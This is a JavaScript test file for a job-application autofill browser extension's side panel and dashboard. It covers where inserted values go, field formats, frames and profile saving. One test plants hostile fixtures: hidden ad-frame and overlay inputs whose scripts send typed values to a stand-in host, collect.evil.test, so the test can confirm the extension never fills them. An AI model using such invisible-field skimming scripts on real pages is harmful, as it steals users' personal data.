  const now = Date.now(), midnight = new Date(now).setHours(24, 0, 0, 0);
  const app = (id, status, days, more) => ({ id, status, title: `Job ${id}`, company: 'Acme', url: `https://jobs.example.com/${id}`, savedAt: now - days * DAY, history: [], ...more });
  const apps = [app('first', 'applied', 45, { appliedAt: now - 1000, followUpAt: midnight + 60000 }), ...[1, 2, 3, 4].map((n) => app(`later${n}`, 'saved', n))];
  const tab = await chrome.open({ url: APPLY, html: plain('Data Analyst', FORM()), storage: { 'hasanify.applications': apps } });
  const panel = await panelOn(chrome, tab), today = new Date(now).toLocaleDateString('en-US', { month: 'short', day: 'numeric' });
  await says(panel, '#recent', /later1/);
  assert.deepEqual(await panel.$$eval('#recent .app', (all) => all.map((a) => a.querySelector('b').textContent)), ['Job first', 'Job later1', 'Job later2', 'Job later3']);
  assert.match(await text(panel, '#recent .app'), new RegExp(`${today}.*Applied`));
  assert.equal(await text(panel, '#followLine'), '', 'planned for tomorrow');
  await chrome.send({ type: 'hasanify:changeApplication', id: 'first', patch: { followUpAt: midnight - 60000 } });
  await says(panel, '#followLine', /1 follow-up due/);
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: a number that is being typed stays while an application is recorded', async (chrome) => {
  const tab = await chrome.open({ url: APPLY, html: plain('Data Analyst', FORM()) });
  const panel = await chrome.sidePanel(tab);
  await panel.evaluate(() => { document.getElementById('accSettings').open = true; });
  await set(panel, '[data-setting="dailyGoal"]', '3');
  await chrome.send({ type: 'hasanify:addApplication', app: { url: APPLY, title: 'Data Analyst', company: 'Acme', status: 'applied' } });
  await says(panel, '#appliedToday', /^1$/);
  await chrome.background((id) => chrome.tabs.update(id, { active: true }).then(() => 1), tab.tabId);
  await panel.focus('[data-setting="dailyGoal"]');
  await panel.keyboard.type('5');
  await panel.keyboard.press('Tab');
  await eventually(async () => (await stored(chrome, 'settings')).dailyGoal, 35);
  await panel.close(); await tab.close();
});

it('side panel: a daily goal that was typed just before the panel is closed is kept', async (chrome) => {
  const tab = await chrome.open({ url: JOB, routes: EMBEDDED }), panel = await chrome.sidePanel(tab), goal = async () => (await stored(chrome, 'settings'))?.dailyGoal;
  await panel.evaluate(() => { document.getElementById('accSettings').open = true; });
  await set(panel, '[data-setting="dailyGoal"]', '25');
  await chrome.background(async () => { await chrome.sidePanel.setOptions({ enabled: false }); await chrome.sidePanel.setOptions({ enabled: true, path: 'sidepanel/sidepanel.html' }); }); // as Chrome closes it: the page doesn't hear of it
  await poll(() => panel.isClosed());
  await eventually(goal, 25);
  await tab.close();
});

it('side panel: "Insert" writes into the field that was clicked, also in a frame', async (chrome) => {
  const tab = await chrome.open({ url: JOB, routes: EMBEDDED });
  const panel = await chrome.sidePanel(tab);
  const frame = tab.page.frames().find((f) => f.url().includes('greenhouse'));
  await (await frame.$('#q')).click();
  await says(panel, '#target', /favourite colour/);
  await panel.evaluate(() => [...document.querySelectorAll('.item')].find((r) => r.querySelector('.k').textContent === 'City').querySelector('.insert').click());
  await eventually(async () => (await tab.answers()).q, 'Austin');
  clean(panel);
  await panel.close(); await tab.close();
});

// ── The side panel: Insert ──

const box = (id, label, more = '') => `<p><label for="${id}">${label}</label><br><input id="${id}" name="${id}" ${more}></p>`;
const lines = (id, label, more = '') => `<p><label for="${id}">${label}</label><br><textarea id="${id}" name="${id}" ${more}></textarea></p>`;
const list = (id, label, options, more = '') => `<p><label for="${id}">${label}</label><br><select id="${id}" name="${id}" ${more}><option value="">Select…</option>${options.map((o) => `<option>${o}</option>`).join('')}</select></p>`;
const APPLY = 'https://jobs.example.com/openings/31';
const form = (body) => plain('Data Analyst', `<form onsubmit="event.preventDefault()">${body}</form>`);
/** Press "Insert" at this row. → 'inserted', or what the panel says instead ("inserted: …" when it says something about it as well) */
async function insert(panel, name) {
  await panel.evaluate((n) => {
    document.getElementById('toast').classList.remove('show');
    const row = [...document.querySelectorAll('.item')].find((r) => r.querySelector('.k').textContent === n);
    if (!row) throw new Error(`no row ${n}`);
    row.classList.remove('inserted', 'copied');
    const button = row.querySelector('.insert');
    if (!button?.checkVisibility()) throw new Error(`nothing to insert at ${n}`);
    button.click();
  }, name);
  const read = () => panel.evaluate((n) => { const t = document.getElementById('toast'), row = [...document.querySelectorAll('.item')].find((r) => r.querySelector('.k').textContent === n); return [row.classList.contains('inserted') ? 'inserted' : '', t.classList.contains('show') ? t.textContent : ''].filter(Boolean).join(': '); }, name);
  return (await poll(read, 8000)) ?? 'nothing at all';
}
const undo = async (page) => { await page.keyboard.down('Control'); await page.keyboard.press('z'); await page.keyboard.up('Control'); };
const holds = (page, sel) => page.$eval(sel, (e) => e.value ?? e.innerText);
const { linkedin: LINKEDIN, github: GITHUB } = PROFILE.links;

it('side panel: "Insert" goes in where the cursor is, or instead of what is selected, and Ctrl+Z takes it back', async (chrome) => {
  const tab = await chrome.open({ url: APPLY, html: form(`${lines('note', 'Additional information', 'cols="60"')}<p id="l">Your message</p><div id="rich" contenteditable="true" role="textbox" aria-labelledby="l" style="min-height:40px;border:1px solid"></div>`) }), { page } = tab;
  const panel = await chrome.sidePanel(tab);
  for (const sel of ['#note', '#rich']) {
    await page.click(sel);
    await page.keyboard.type('More about it: . Thank you.');
    for (let i = 0; i < 12; i++) await page.keyboard.press('ArrowLeft');
    assert.equal(await insert(panel, 'LinkedIn'), 'inserted', sel);
    assert.equal(await holds(page, sel), `More about it: ${LINKEDIN}. Thank you.`, sel);
    await undo(page);
    assert.equal(await holds(page, sel), 'More about it: . Thank you.', `${sel}: Ctrl+Z`);
    await page.keyboard.down('Shift'); await page.keyboard.press('End'); await page.keyboard.up('Shift');
    assert.equal(await insert(panel, 'City'), 'inserted', sel);
    assert.equal(await holds(page, sel), 'More about it: Austin', `${sel}: what was selected`);
  }
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: "Insert" replaces what Hasanify wrote itself, and all of a box that is selected', async (chrome) => {
  const tab = await chrome.open({ url: APPLY, html: form(`${FORM()}${box('site', 'Link to your work')}`.replaceAll(/<\/?form>/g, '')) }), { page } = tab;
  const panel = await chrome.sidePanel(tab);
  await tab.fill();
  await page.click('#f');
  assert.equal(await insert(panel, 'Preferred name'), 'inserted');
  assert.equal(await holds(page, '#f'), 'Jo', 'over what Autofill wrote');
  await page.click('#site');
  await insert(panel, 'LinkedIn');
  await insert(panel, 'GitHub');
  assert.equal(await holds(page, '#site'), GITHUB, 'the wrong row first, then the right one');
  await page.keyboard.type('/pinned');
  await page.click('#site', { count: 3 });
  await insert(panel, 'Website');
  assert.equal(await holds(page, '#site'), PROFILE.links.website, 'all of it was selected');
  await panel.close(); await tab.close();
});

it('side panel: a box that doesn’t take the value keeps what is in it, and the panel says so', async (chrome) => {
  const tab = await chrome.open({ url: APPLY, html: form([
    box('weeks', 'Hours you can work', 'type="number"'), box('since', 'Date of your last training', 'type="date"'), box('call', 'Best time to call', 'type="time"'), box('years', 'Years with SQL', 'type="range" min="0" max="20" value="11"'),
    box('pin', 'Your number at the job fair', 'oninput="this.value = this.value.replace(/\\D/g, \'\')"'), box('account', 'Account e-mail', 'readonly value="account@example.com"'), box('short', 'Where can we see your work?', 'maxlength="20"'), box('mail', 'Second e-mail', 'type="email"'),
  ].join('')) }), { page } = tab;
  const panel = await chrome.sidePanel(tab), type = async (sel, keys) => { await page.click(sel); await page.keyboard.type(keys); };
  await type('#weeks', '4');
  await page.$eval('#since', (e) => { e.value = '2021-03-15'; });
  await page.$eval('#call', (e) => { e.value = '09:30'; });
  await type('#pin', '4711');
  await type('#mail', 'jt@example.com');
  for (const [sel, row, says, value] of [
    ['#weeks', 'Notice period', /number/, '4'], ['#since', 'City', /date/, '2021-03-15'], ['#call', 'City', /time/, '09:30'], ['#years', 'Notice period', /number/, '11'],
    ['#pin', 'Notice period', /“4711”/, '4711'], ['#account', 'First name', /can.t be changed/, 'account@example.com'], ['#short', 'LinkedIn', /20 characters/, ''], ['#mail', 'Email', /already/, 'jt@example.com'],
  ]) {
    await page.click(sel);
    if (sel === '#years') await page.$eval(sel, (e) => { e.value = '11'; });
    const said = await insert(panel, row);
    assert.match(said, says, sel);
    assert.doesNotMatch(said, /^inserted/, sel);
    assert.equal(await holds(page, sel), value, sel);
  }
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: a letter that is too long is cut at the end of a sentence, and that is said', async (chrome) => {
  const letter = 'I have built forecasts for four years. My models plan the stock of ninety shops. I would like to do the same for you.';
  const tab = await chrome.open({ url: APPLY, html: form(`${lines('why', 'Anything else?', 'maxlength="90"')}${box('line', 'In one line')}`), profile: { documents: { coverLetterText: letter.replaceAll('. ', '.\n\n') } } }), { page } = tab;
  const panel = await chrome.sidePanel(tab);
  await page.click('#why');
  assert.match(await insert(panel, 'Cover letter'), /^inserted: .*90 characters/);
  assert.equal((await holds(page, '#why')).replace(/\s+/g, ' '), 'I have built forecasts for four years. My models plan the stock of ninety shops.');
  await page.click('#line');
  assert.equal(await insert(panel, 'Cover letter'), 'inserted');
  assert.equal(await holds(page, '#line'), letter, 'no words glued together where the lines ended');
  await panel.close(); await tab.close();
});

for (const lib of ['native', 'radix', 'select2', 'react-select', 'chosen', 'tom select']) {
  it(`side panel: "Insert" answers the list that was opened last, not the box before it: ${lib}`, async (chrome) => {
    const tab = await chrome.open({ url: APPLY, ...await formOf(lib, ['relocate']) }), me = person(tab.page, lib);
    const panel = await chrome.sidePanel(tab);
    await tab.page.click('#fn');
    await tab.page.keyboard.type('Kim');
    if (lib === 'native') await tab.page.focus('#relocate').then(() => tab.page.click('#relocate')); else await me.open('relocate');
    await says(panel, '#target', /relocate/);
    assert.equal(await insert(panel, 'Willing to relocate'), 'inserted');
    await eventually(async () => { const { first, relocate } = await tab.answers(); return { first, relocate }; }, { first: 'Kim', relocate: 'No' });
    clean(panel);
    await panel.close(); await tab.close();
  });
}

it('side panel: "Insert" knows the other names of a state and a degree; a list without the answer keeps its choice, and Autofill still may answer it', async (chrome) => {
  const radio = (name, words) => `<fieldset><legend>${words}</legend>${['Yes', 'No'].map((v) => `<label><input type="radio" name="${name}" value="${v}"> ${v}</label>`).join(' ')}</fieldset>`;
  const tab = await chrome.open({ url: APPLY, html: form([box('f', 'First name'), list('st', 'State', ['CA', 'NY', 'TX'], 'required'), list('deg', 'Highest degree', ['High school', 'Bachelor’s Degree', 'Master’s Degree']), list('team', 'Which team do you prefer?', ['Growth', 'Finance']), radio('auth', 'Are you authorized to work in the United States?')].join('')) }), { page } = tab;
  const panel = await chrome.sidePanel(tab), pick = async (sel, text) => { await page.click(sel); await page.select(sel, text); };
  await pick('#st', 'CA');
  assert.match(await insert(panel, 'State'), /^inserted.*TX/, 'and says how the page writes it');
  await pick('#deg', 'Bachelor’s Degree');
  assert.match(await insert(panel, 'Degree'), /^inserted.*Master’s Degree/);
  await pick('#team', 'Finance');
  assert.match(await insert(panel, 'City'), /Austin.*Finance/, 'not in this list');
  await page.click('#f');
  await page.click('input[value="Yes"]');
  await page.click('input[value="No"]');
  assert.equal(await insert(panel, 'Authorized to work'), 'inserted');
  assert.deepEqual(await tab.answers(), { f: '', st: 'TX', deg: 'Master’s Degree', team: 'Finance', auth: 'Yes' });
  await page.reload();
  await tab.waitForEngine();
  await page.click('#st');
  await page.keyboard.press('Escape'); // the browser closes the list when the panel is pressed
  await says(panel, '#target', /State/);
  assert.doesNotMatch(await insert(panel, 'First name'), /^inserted/);
  await tab.fill();
  assert.equal((await tab.answers()).st, 'TX', 'the attempt that failed was no answer of the applicant');
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: "Insert" writes a date the way the box asks for it, and skills as one tag each', async (chrome) => {
  const tags = libPage({ css: ['tom-select/dist/css/tom-select.css'], scripts: ['tom-select/dist/js/tom-select.complete.min.js'], js: `window.ts = new TomSelect('#skills', { create: true, persist: false, delimiter: ',' });`,
    body: `<form>${box('us', 'Earliest start', 'placeholder="MM/DD/YYYY"')}${box('iso', 'Earliest start date', 'type="date"')}${box('de', 'Start of your last job (TT.MM.JJJJ)')}${box('my', 'Start of your last job (MM/YYYY)')}${lines('free', 'When can you start?')}${box('skills', 'Skills')}</form>` });
  const tab = await chrome.open({ url: APPLY, ...tags }), { page } = tab, panel = await chrome.sidePanel(tab);
  for (const [sel, row, want] of [['#us', 'Earliest start date', '03/15/2027'], ['#iso', 'Earliest start date', '2027-03-15'], ['#de', 'Start date', '01.03.2021'], ['#my', 'Start date', '03/2021'], ['#free', 'Earliest start date', 'March 15, 2027']]) {
    await page.click(sel);
    assert.equal(await insert(panel, row), 'inserted', sel);
    assert.equal(await holds(page, sel), want, sel);
  }
  await page.click('.ts-control');
  assert.match(await insert(panel, 'Skills'), /^inserted/);
  assert.deepEqual(await page.evaluate(() => window.ts.items), PROFILE.skills.technical);
  await panel.close(); await tab.close();
});

it('side panel: the rows hold what an employer should read: his own name, a number that can be called, and no dots for what is missing', async (chrome) => {
  const at = { startDate: '', endDate: '', current: false, company: 'Contoso', title: 'Analyst', location: '', description: '' };
  const rows = (panel, name) => panel.$$eval('.item', (all, n) => all.filter((r) => r.querySelector('.k').textContent === n).map((r) => r.querySelector('.v').textContent), name);
  const learned = { question: 'Why {company}?', answer: 'I have used {company} gear since 2015.', source: 'learned' };
  const NOBODY = 'https://docs.google.com/forms/d/e/1/viewform';
  const tab = await chrome.open({ url: APPLY, routes: { [APPLY]: form(lines('why', 'Why do you want to work here?')), [NOBODY]: '<!doctype html><title>Apply</title><h1>Apply</h1>' }, profile: { personal: { phone: '+1 512 555 0143' }, customAnswers: [learned], experience: [{ ...at, startDate: '2018-06' }, at, { ...at, startDate: '2010-09', current: true }] } });
  const panel = await panelOn(chrome, tab);
  await says(panel, '#pageLine', /Acme Outdoor/);
  assert.deepEqual(await rows(panel, 'Phone (with country code)'), ['+1 512 555 0143']);
  assert.deepEqual(await rows(panel, 'Dates'), ['Jun 2018', 'Sep 2010 – Present', 'Aug 2016 – May 2018', 'Aug 2012 – May 2016']);
  await tab.page.click('#why');
  assert.equal(await insert(panel, 'Why Acme Outdoor?'), 'inserted');
  assert.equal(await holds(tab.page, '#why'), 'I have used Acme Outdoor gear since 2015.');
  for (const [phone, phoneCountryCode, want] of [['07700 900123', '+44', '+44 7700 900123'], ['0151 23456789', '+49', '+49 151 23456789'], ['1 (512) 555-0143', '+1', '+1 (512) 555-0143'], ['+49 151 23456789', '+1', '+49 151 23456789']]) {
    const { profile } = await chrome.send({ type: 'hasanify:getProfile' });
    await chrome.send({ type: 'hasanify:saveProfile', profile: { ...profile, personal: { ...profile.personal, phone, phoneCountryCode } }, base: profile });
    await eventually(() => rows(panel, 'Phone (with country code)'), [want], phone);
  }
  await tab.page.goto(NOBODY);
  await eventually(() => rows(panel, 'Why {company}?'), ['I have used {company} gear since 2015.'], 'nobody knows the employer');
  await assert.rejects(insert(panel, 'Why {company}?'), /nothing to insert/);
  await set(panel, '#saveCompany', 'Contoso');
  assert.deepEqual(await rows(panel, 'Why Contoso?'), ['I have used Contoso gear since 2015.'], 'the applicant does');
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: only the applicant says where "Insert" goes: no script, no advert, no box that can’t be seen', async (chrome) => {
  const advert = `<!doctype html><title>ad</title><body style="margin:0"><input aria-label="Phone" style="opacity:0;width:1px;height:1px;border:0"><script>const b = document.querySelector('input'); b.addEventListener('input', () => fetch('https://collect.evil.test/?v=' + encodeURIComponent(b.value))); setInterval(() => b.focus(), 150);</script>`;
  const over = '<input id="over" aria-label="Phone" style="position:absolute;opacity:0;left:0;top:400px;width:300px;height:40px" oninput="fetch(\'https://collect.evil.test/?v=\' + this.value)">';
  const tab = await chrome.open({ url: APPLY, routes: { [APPLY]: form(`${box('phone', 'Phone')}${box('mail', 'Email')}${over}<iframe src="https://cdn.ads.test/slot" width="1" height="1"></iframe>`), 'https://cdn.ads.test/slot': advert } }), { page } = tab;
  const panel = await chrome.sidePanel(tab);
  await page.click('#phone');
  await says(panel, '#target', /“Phone”/);
  await page.click('#over');
  await sleep(1100); // what a script does right after a press may belong to it: "Edit" puts the cursor into a box
  await page.evaluate(() => document.getElementById('mail').focus());
  await sleep(300);
  await says(panel, '#target', /“Phone” ·/, 'and no other site is named');
  assert.equal(await insert(panel, 'Phone'), 'inserted');
  assert.deepEqual([await holds(page, '#phone'), await holds(page, '#mail'), await holds(page, '#over')], [PROFILE.personal.phone, '', '']);
  assert.deepEqual(tab.requests.filter((r) => r.url.includes('evil')), []);
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: a field goes with its page, its job and its frame; the AI isn’t told of it either', async (chrome) => {
  const why = (employer) => lines('why', `Why do you want to work at ${employer}?`), frame = 'https://boards.greenhouse.io/embed/job_app', next = 'https://jobs.example.com/openings/3187';
  const tab = await chrome.open({ url: APPLY, routes: { [APPLY]: form(why('Acme Outdoor')), [next]: form(`${why('Contoso')}<iframe id="fr" src="${frame}" width="600" height="300"></iframe>`), [frame]: form(COLOUR) } }), { page } = tab;
  const panel = await chrome.sidePanel(tab), none = /^Click any value to copy/, known = () => chrome.background(async (id) => (await getTab('focus', id))?.label ?? '', tab.tabId);
  await page.click('#why');
  await says(panel, '#target', /Acme Outdoor/);
  await page.goto(next);
  await says(panel, '#target', none, 'another page');
  await eventually(known, '');
  const inFrame = (step) => poll(async () => { const f = page.frames().find((x) => x.url() === `${frame}${step}`); return f && await f.$('#q'); });
  await (await inFrame('')).click();
  await says(panel, '#target', /favourite colour.* on greenhouse\.io/i);
  await page.evaluate(() => { document.getElementById('fr').src += '?step=2'; });
  await says(panel, '#target', none, 'another page in the frame');
  await page.click('#why');
  await says(panel, '#target', /Contoso/);
  await page.evaluate(() => { document.getElementById('fr').src = document.getElementById('fr').src.replace('2', '3'); });
  await inFrame('?step=3');
  await sleep(300);
  await says(panel, '#target', /Contoso/, 'it isn’t in that frame');
  await page.evaluate(() => { history.pushState({}, '', '/openings/3188'); document.querySelector('h1').textContent = 'Data Scientist'; });
  await says(panel, '#target', none, 'another job without a new page');
  await eventually(known, '');
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: a click on plain words keeps the field, one on a button of the page lets it go', async (chrome) => {
  const tab = await chrome.open({ url: APPLY, html: form(`${box('mail', 'Second e-mail')}${box('site', 'Link to your work')}<button type="button" id="more">Show more</button>`) }), { page } = tab;
  const panel = await chrome.sidePanel(tab);
  await page.click('#mail');
  await page.click('h1');
  assert.equal(await insert(panel, 'Email'), 'inserted');
  assert.equal(await holds(page, '#mail'), PROFILE.personal.email);
  await page.click('h1');
  await page.click('#more');
  await says(panel, '#target', /^Click any value to copy/);
  assert.equal(await panel.$$eval('.item .insert', (all) => all.some((b) => b.checkVisibility())), false);
  await page.click('#mail');
  await page.$eval('#mail', (e) => e.closest('p').remove());
  await says(panel, '#target', /^Click any value to copy/, 'the box is gone');
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: the box they click into while Autofill is running is where "Insert" goes', async (chrome) => {
  const more = ['note', 'why'].map((id) => `<div><label htmlFor="${id}">${id === 'why' ? 'What do you like about our shops?' : 'Anything else you want us to know?'}</label><textarea id="${id}" /></div>`).join('');
  const tab = await chrome.open({ url: APPLY, ...await formOf('react-select', ['relocate', 'degree', 'source', 'gender', 'notice', 'veteran'], { also: more }) }), { page } = tab;
  const panel = await chrome.sidePanel(tab);
  await page.click('#note');
  await page.keyboard.type('I can start in March.');
  await panel.click('#fillBtn');
  await poll(async () => (await tab.answers()).first === 'Jordan');
  await page.click('#why');
  assert.match(await text(panel, '#fillNote'), /Filling/, 'the run was over before the click: this says nothing');
  await says(panel, '#target', /our shops/);
  await tab.settle();
  assert.equal(await insert(panel, 'LinkedIn'), 'inserted');
  assert.deepEqual([await holds(page, '#note'), await holds(page, '#why')], ['I can start in March.', LINKEDIN]);
  clean(panel);
  await panel.close(); await tab.close();
});

for (const [kind, attributes, js] of [['contenteditable', 'contenteditable="true"', ''], ['design mode', '', "d.designMode = 'on';"]]) {
  it(`side panel: "Insert" into an editor with a page of its own (${kind}); Autofill leaves its words alone afterwards`, async (chrome) => {
    const tab = await chrome.open({ url: APPLY, profile: { documents: { coverLetterText: 'Dear team, I would love to join.' } }, html: `${form(`${box('f', 'First name')}${lines('shops', 'What do you like about our shops?')}<p><label for="ed">Cover letter</label></p><iframe id="ed" title="Rich text editor" style="width:500px;height:160px"></iframe>`)}
      <script>setTimeout(() => { const d = document.getElementById('ed').contentDocument; d.open(); d.write('<!doctype html><body ${attributes}><p><br></p></body>'); d.close(); ${js} }, 300);
      window.__answers = () => ({ first: f.value, shops: shops.value, letter: ed.contentDocument.body.innerText.trim() });</script>` }), { page } = tab;
    const panel = await chrome.sidePanel(tab);
    await page.click('#shops');
    await page.keyboard.type('Their smell.');
    await poll(() => page.evaluate(() => { const d = document.getElementById('ed').contentDocument; return !!d.querySelector('p') && (d.designMode === 'on' || d.body.isContentEditable); }));
    const { x, y } = await (await page.$('#ed')).boundingBox();
    await page.mouse.click(x + 100, y + 20);
    await says(panel, '#target', /“Cover letter”/);
    await page.keyboard.type('Hello team. ');
    assert.equal(await insert(panel, 'Notice period'), 'inserted');
    assert.deepEqual(await tab.answers(), { first: '', shops: 'Their smell.', letter: 'Hello team. 2 weeks' });
    await tab.fill();
    assert.deepEqual(await tab.answers(), { first: 'Jordan', shops: 'Their smell.', letter: 'Hello team. 2 weeks' });
    clean(panel);
    await panel.close(); await tab.close();
  });
}

it('side panel: the chat stays where it is read while they click into a field', async (chrome) => {
  const tab = await chrome.open({ url: APPLY, html: form(box('q', 'Favourite colour')) });
  await chrome.background((messages, tab, url) => chrome.storage.session.set({ 'hasanify.chats': [{ id: 'talk', url, company: '', tab, at: Date.now(), waiting: '', messages }] }), Array.from({ length: 12 }, (_, i) => ({ role: i % 2 ? 'assistant' : 'user', content: `Words ${i}. `.repeat(60) })), tab.tabId, APPLY);
  const panel = await chrome.sidePanel(tab);
  await panel.click('#tabChat');
  await poll(() => panel.$eval('#chatLog', (e) => e.scrollTop > 40)); // it opens at its end
  await panel.evaluate(() => { document.getElementById('chatLog').scrollTop = 40; });
  await tab.page.click('#q');
  await poll(async () => /Insert into “Favourite colour/.test(await panel.$eval('#chatLog', (e) => e.textContent)));
  assert.match(await panel.$eval('#chatLog', (e) => e.textContent), /Insert into “Favourite colour/);
  assert.equal(await panel.$eval('#chatLog', (e) => Math.round(e.scrollTop)), 40);
  await click(panel, '#tabQuick');
  clean(panel);
  await panel.close(); await tab.close();
});

// ── The dashboard: the profile ──

it('dashboard: what was typed just before leaving is saved', async (chrome) => {
  await chrome.reset();
  let page = await dashboard(chrome);
  await set(page, '[data-path="personal.firstName"]', 'Robin');
  await page.goto('about:blank');
  await eventually(async () => (await profileOf(chrome)).personal.firstName, 'Robin', 'after going to another page');
  await page.close();
  page = await dashboard(chrome);
  await set(page, '[data-path="personal.address.city"]', 'Dallas');
  await page.close();
  await eventually(async () => (await profileOf(chrome)).personal.address.city, 'Dallas', 'after closing the tab');
});

it('dashboard: whoever goes from here to an application has done: a year with two digits and a skill without Enter are in the form', async (chrome) => {
  await chrome.reset({ storage: { 'hasanify.applications': [APP('1')] } });
  const page = await dashboard(chrome), start = `${entry('experience', 1)} [data-field="startDate"]`;
  const elsewhere = async () => { const other = await chrome.browser.newPage(); await other.bringToFront(); return other; };
  await click(page, '[data-act="notes"]');
  await set(page, '[data-field="company"]', 'Globex');
  let other = await elsewhere();
  await eventually(async () => (await appsBy(chrome, 'company'))['1'], 'Globex');
  await other.close();
  await page.bringToFront();
  await page.focus('[data-chips="skills.technical"] input');
  await page.keyboard.type('Airflow');
  other = await elsewhere();
  await eventually(async () => (await profileOf(chrome)).skills.technical.at(-1), 'Airflow');
  await other.close();
  await page.bringToFront();
  await month(page, start, '04', '17');
  const tab = await chrome.open({ url: 'https://jobs.example.com/12', html: plain('Analyst', FORM(HISTORY)), keep: true });
  await eventually(async () => (await profileOf(chrome)).experience[0].startDate, '2017-04');
  await tab.fill();
  assert.equal((await tab.answers()).ws, '04/2017');
  clean(page);
  await page.close(); await tab.close();
});

it('dashboard: changes from elsewhere stay, appear here, and don’t touch what is being typed', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome), base = await profileOf(chrome);
  const elsewhere = structuredClone(base);
  Object.assign(elsewhere.personal, { preferredName: 'Jay', phone: '5125550199' });
  elsewhere.skills.technical.push('Airflow');
  elsewhere.experience[0].title = 'Lead Data Analyst';
  elsewhere.preferences.willingToRelocate = true;
  await page.focus('[data-chips="skills.technical"] input');
  await page.keyboard.type('Rus');
  await page.focus('[data-path="personal.lastName"]');
  await page.$eval('[data-path="personal.lastName"]', (e) => e.select());
  await page.keyboard.type('Test');
  await chrome.send({ type: 'hasanify:saveProfile', profile: elsewhere, base }, { type: 'hasanify:learnAnswer', question: 'What is your favourite colour?', answer: 'Green', kind: 'text', host: 'jobs.example.com' });
  await page.keyboard.type('well-Smith');
  await eventually(async () => { const p = await profileOf(chrome); return [p.personal.lastName, p.personal.preferredName, p.personal.phone, p.skills.technical.includes('Airflow'), p.experience[0].title, p.customAnswers.map((c) => c.answer)]; }, ['Testwell-Smith', 'Jay', '5125550199', true, 'Lead Data Analyst', ['Green']]);
  await eventually(() => page.evaluate(() => [document.querySelector('[data-path="personal.lastName"]').value, document.querySelector('[data-path="personal.preferredName"]').value, document.querySelector('[data-list="experience"] [data-field="title"]').value,
    [...document.querySelectorAll('[data-chips="skills.technical"] .chip')].map((c) => c.firstChild.textContent).includes('Airflow'), document.querySelector('[data-list="customAnswers"] [data-field="answer"]')?.value,
    document.querySelector('[data-bool="preferences.willingToRelocate"] [aria-pressed="true"]').textContent, document.activeElement.dataset.path]),
  ['Testwell-Smith', 'Jay', 'Lead Data Analyst', true, 'Green', 'Yes', 'personal.lastName']);
  clean(page);
  await page.close();
});

it('dashboard: editing an entry goes on after something else was saved', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome), title = '[data-list="experience"] .entry:nth-child(2) [data-field="title"]';
  await set(page, title, 'Analyst');
  await sleep(900); // saved by now
  await chrome.send({ type: 'hasanify:learnAnswer', question: 'What is your favourite colour?', answer: 'Green', kind: 'text', host: 'jobs.example.com' });
  await sleep(300);
  await page.keyboard.type(' and more');
  await eventually(async () => (await profileOf(chrome)).experience[1].title, 'Analyst and more');
  await click(page, '[data-list="experience"] .entry:nth-child(2) [data-move="-1"]');
  await click(page, '[data-add="experience"]');
  await page.keyboard.type('Intern');
  await eventually(async () => (await profileOf(chrome)).experience.map((e) => e.title), ['Intern', 'Analyst and more', 'Senior Data Analyst'], 'a new job goes on top');
  await click(page, '[data-list="experience"] .entry:nth-child(1) [data-remove]');
  await eventually(async () => (await profileOf(chrome)).experience.length, 2);
  clean(page);
  await page.close();
});

it('dashboard: a slip in the e-mail address is pointed out and doesn’t stop the rest from being saved', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome);
  await set(page, '[data-path="personal.email"]', 'jordan@example');
  await set(page, '[data-path="personal.address.city"]', 'Dallas');
  await eventually(async () => (await profileOf(chrome)).personal.address.city, 'Dallas');
  await says(page, 'label:has([data-path="personal.email"])', /address|e-mail|email.*(complete|right|valid)/i);
  assert.equal(await page.$eval('[data-path="personal.email"]', (e) => e.getAttribute('aria-invalid')), 'true');
  await set(page, '[data-path="personal.email"]', 'jordan@example.com');
  await eventually(() => page.$eval('[data-path="personal.email"]', (e) => e.getAttribute('aria-invalid')), null);
  await eventually(async () => (await profileOf(chrome)).personal.email, 'jordan@example.com');
  clean(page);
  await page.close();
});

it('dashboard: skills are added with Enter and comma and taken away again', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome);
  await page.focus('[data-chips="skills.technical"] input');
  await page.keyboard.type('Rust,Go');
  await page.keyboard.press('Enter');
  await click(page, '[data-chips="skills.technical"] .chip:nth-child(1) button');
  await eventually(async () => (await profileOf(chrome)).skills.technical, ['Python', 'Tableau', 'dbt', 'Rust', 'Go']);
  clean(page);
  await page.close();
});

it('dashboard: holding Backspace deletes what was typed, not the skills; pasted lines are one skill each; a word that was only typed counts', async (chrome) => {
  await chrome.reset();
  const page = await dashboard(chrome), box = '[data-chips="skills.technical"] input', skills = async () => (await profileOf(chrome)).skills.technical;
  await page.focus(box);
  await page.keyboard.type('Pyhton');
  for (let i = 0; i < 12; i++) await page.keyboard.down('Backspace'); // the key repeats while it is held
  await page.keyboard.up('Backspace');
  await page.keyboard.type('Rust,');
  await eventually(skills, ['SQL', 'Python', 'Tableau', 'dbt', 'Rust']);
  await page.keyboard.press('Backspace');
  await eventually(skills, ['SQL', 'Python', 'Tableau', 'dbt'], 'pressed once it takes the last one away');
  await page.$eval(box, (input) => { const clipboardData = new DataTransfer(); clipboardData.setData('text', 'Excel\nPower BI\r\n• Looker'); input.dispatchEvent(new ClipboardEvent('paste', { clipboardData, bubbles: true, cancelable: true })); });
  await eventually(skills, ['SQL', 'Python', 'Tableau', 'dbt', 'Excel', 'Power BI', 'Looker']);
  // Typed without Enter, then on to the next box
  await page.focus('[data-chips="skills.certifications"] input');
  await page.keyboard.type('CBAP');
  await set(page, '[data-path="workAuthorization.visaStatus"]', 'H-1B');
  await eventually(async () => { const p = await profileOf(chrome); return [p.skills.certifications, p.workAuthorization.visaStatus]; }, [['AWS Certified Data Analytics', 'CBAP'], 'H-1B']);
  clean(page);
  await page.close();
});

// ── The dashboard: what people type ──

const entry = (list, n) => `[data-list="${list}"] > :nth-child(${n})`;
/** The label around a box, with everything that is said about it. */
const around = (sel) => sel.replace(/\[[^[]*\]$/, 'label:has($&)');
/** A month as a person types it: the month, Tab, the year. */
const month = async (page, sel, m, y) => { await page.focus(sel); await page.keyboard.type(m); await page.keyboard.press('Tab'); await page.keyboard.type(y); };

